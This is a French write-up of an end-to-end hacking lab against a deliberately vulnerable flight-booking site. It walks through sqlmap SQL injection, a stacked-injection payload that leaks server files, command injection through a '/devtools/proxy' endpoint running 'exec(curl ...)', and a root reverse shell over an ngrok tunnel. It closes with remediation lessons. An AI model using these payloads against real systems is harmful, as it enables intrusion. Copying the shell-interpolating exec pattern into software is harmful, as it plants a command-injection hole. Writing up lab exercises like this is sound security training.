# 📝 Write-up — Travely (kill-chain complète)

|                |                                                                |
| -------------- | -------------------------------------------------------------- |
| **Plateforme** | Zeroday Academy — lab bout-en-bout                             |
| **Catégorie**  | Web → RCE → Privesc (end-to-end)                               |
| **Difficulté** | —                                                              |
| **Date**       | oct. 2026                                                      |
| **Flag**       | `FLAG{k1ll_ch4in_r00t_3xfil_travely}`                          |
| **Usage LLM**  | mise en forme des notes de solve (aucune aide à la résolution) |

> Host générique ci-dessous : `<TARGET>` = `c-xxxx.n0.zerXXXXXXXXXXXy.com` (change à chaque instance).

## 1. Énoncé

Lab de hacking **bout en bout** : un site de réservation de vols, sans faille indiquée, à traiter comme une vraie application. Objectif : compromission complète jusqu'au flag. Méthodo classique : recon → cartographie → exploitation → post-exploitation.

## 2. Recon & analyse

- Site mono-page, 6 sections (home, about, destination, packages, gallery, contact). Boutons secondaires cassés/inexistants.
- Formulaire de recherche : 4 champs (`destination`, `people`, `checkin`, `checkout`). Les résultats sont toujours Paris → Rome quelle que soit l'entrée (données figées du lab), et `people` accepte même du négatif → validation absente côté serveur = odeur de code peu sécurisé.
- **Wappalyzer** : Node.js / **Express**, HTTP/2, CDN Unpkg.
- Le formulaire envoie un `POST /search-travel` (JSON), le rendu passe par `GET /search`.
- **FFUF** sur la racine :
    ```bash
    ffuf -u https://<TARGET>/FUZZ -w SecLists/Discovery/Web-Content/common.txt
    # → /search (200), /assets (301), /favicon.ico (200)
    ```

## 3. Résolution (kill-chain)

**Étape 1 — SQLi sur `checkin` (POST /search-travel)**

```bash
sqlmap -u "https://<TARGET>/search-travel" \
  --data="checkin=1/2/2025&checkout=3/2/2025&destination=rome&people=2" \
  --batch --level=5 --risk=3
```

Paramètre `checkin` injectable : **boolean-based blind**, **error-based (EXTRACTVALUE)** et **time-based blind**. Back-end : **MySQL ≥ 5.1 (fork MariaDB)**.

Cartographie du schéma (du plus large au plus précis) :

```bash
sqlmap ... -p checkin --batch --dbs                    # → flightdb
sqlmap ... -p checkin --batch -D flightdb --tables      # → asset, flights, messages, products, users
```

**Étape 2 — Écriture de fichier via la table `asset` → fuite de code serveur**

En testant le bon nombre de colonnes de `asset`, on arrive à insérer une entrée pointant un fichier, récupérable ensuite via l'endpoint `/files/<id>` :

```bash
curl -X POST https://<TARGET>/search-travel \
  --data-urlencode "checkin=2025-10-24', '2025-10-30', '06:30', '2h 15m', 'Air France', 150.00, 5, 235, 'test'); SELECT 1-- -" \
  --data-urlencode "destination=rome" --data-urlencode "people=3"
# puis :
# https://<TARGET>/files/leak123  → le fichier s'affiche
```

Le dump du fichier révèle plusieurs endpoints de l'app, un commentaire contenant le flag, **et le code vulnérable** :

```js
// Vulnérabilité RCE par injection dans `curl`
exec(`curl ${target}`, (err, stdout, stderr) => {
	if (err) return res.status(500).send(stderr || err.message);
	res.send(`<pre>${stdout}</pre>`);
});
```

**Étape 3 — RCE via `/devtools/proxy` (command injection)**

L'endpoint proxy passe `url` directement à `exec("curl ...")` → injection de commande :

```bash
curl -G "https://<TARGET>/devtools/proxy" \
  --data-urlencode "url=http://127.0.0.1;whoami"
# → root
```

Le serveur tourne **en root**. Reco de l'environnement :

```bash
curl -G "https://<TARGET>/devtools/proxy" \
  --data-urlencode "url=http://127.0.0.1; which bash python3 python nc; echo ---; cat /etc/os-release | head -1"
# → /usr/bin/bash, /usr/bin/python3 ; Debian GNU/Linux 12 (bookworm)
```

**Étape 4 — Reverse shell → contrôle total**

Listener local + tunnel public ngrok (pour exposer un `host:port` joignable par le serveur) :

```bash
ncat -lvnp 4444
# ngrok tcp 4444  → 0.tcp.ngrok.io:xxxxx (à mettre dans le reverse shell)
```

Via l'injection `/devtools/proxy`, déclencher un reverse shell bash vers le tunnel → shell **root** sur la cible.

**Étape 5 — Récupération du flag**

```bash
root@...:/app# cd ; cat flag.txt
FLAG{k1ll_ch4in_r00t_3xfil_travely}
```

## 4. Exploit & preuves

- **Point d'entrée** : SQLi sur `checkin` → schéma `flightdb` (tables `asset, flights, messages, products, users`).
- **Pivot** : INSERT dans `asset` + endpoint `/files/<id>` → lecture de fichiers serveur (fuite de code et d'endpoints).
- **RCE** : `/devtools/proxy?url=` → `exec(curl ${url})` → command injection, exécutée **en root**.
- **Accès** : reverse shell bash via tunnel ngrok → root sur le conteneur (`/app`, Express 5, mysql2).
- **Post-exploitation** : dump de `users` (colonnes `id, username, email, password, salt, role` — table vide dans cette instance) et `messages` (`id, name, email, message`).

_(Captures sqlmap, dump du fichier leak, shell root → à joindre dans `./assets/`.)_

## 5. Leçon à retenir

- **Une appli = une chaîne de failles, pas une seule.** Ne pas s'arrêter au premier flag trouvé dans un commentaire : la vraie compromission, c'est SQLi → écriture de fichier → fuite de code → RCE → root.
- **La recon paie** : FFUF + la fuite de fichiers ont exposé `/files` et `/devtools/proxy`, invisibles depuis l'UI. Sans énumération, pas de RCE.
- **`exec()` avec une entrée utilisateur = command injection** : en Node, `exec(\`curl ${url}\`)`est la faute classique. Correctif :`execFile`/`spawn` avec arguments séparés, jamais d'interpolation shell. Ici aggravé par un process qui tourne **en root**.
- **SQLi = exposition du schéma complet** : même avec un `salt` en base, l'exposition des credentials est un finding critique à part entière.
- **Validation d'entrée absente** (people négatif) était le premier signal d'une appli à tester en profondeur.
